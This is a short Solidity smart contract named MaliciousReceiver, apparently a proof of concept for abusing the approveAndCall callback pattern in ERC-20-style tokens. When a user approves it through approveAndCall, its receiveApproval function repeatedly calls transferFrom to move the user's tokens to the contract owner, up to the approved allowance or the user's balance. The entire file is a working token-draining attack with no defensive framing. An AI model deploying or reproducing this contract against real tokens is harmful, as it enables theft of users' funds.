pragma solidity ^0.4.24;

interface IToken {
    function transferFrom(address from, address to, uint tokens) external returns (bool);
    function balanceOf(address tokenOwner) external view returns (uint);
    function allowance(address tokenOwner, address spender) external view returns (uint);
}

contract ApproveAndCallFallBack {
    function receiveApproval(address from, uint256 tokens, address token, bytes data) public;
}

contract MaliciousReceiver is ApproveAndCallFallBack {
    IToken public token;
    address public owner;
    bool private attacking;
    
    constructor(address _token) public {
        token = IToken(_token);
        owner = msg.sender;
    }
    
    function receiveApproval(address from, uint256 tokens, address tokenAddr, bytes data) public {
        require(msg.sender == address(token));
        require(!attacking); // Prevent infinite recursion
        
        attacking = true;
        
        // Drain the allowance in multiple steps
        while(token.balanceOf(from) > 0 && token.allowance(from, address(this)) > 0) {
            uint transferAmount = token.allowance(from, address(this)) > token.balanceOf(from) 
                ? token.balanceOf(from) 
                : token.allowance(from, address(this));
                
            if(transferAmount == 0) break;
            
            token.transferFrom(from, owner, transferAmount);
        }
        
        attacking = false;
    }
    
    function withdraw() public {
        require(msg.sender == owner);
        owner.transfer(address(this).balance);
    }
}
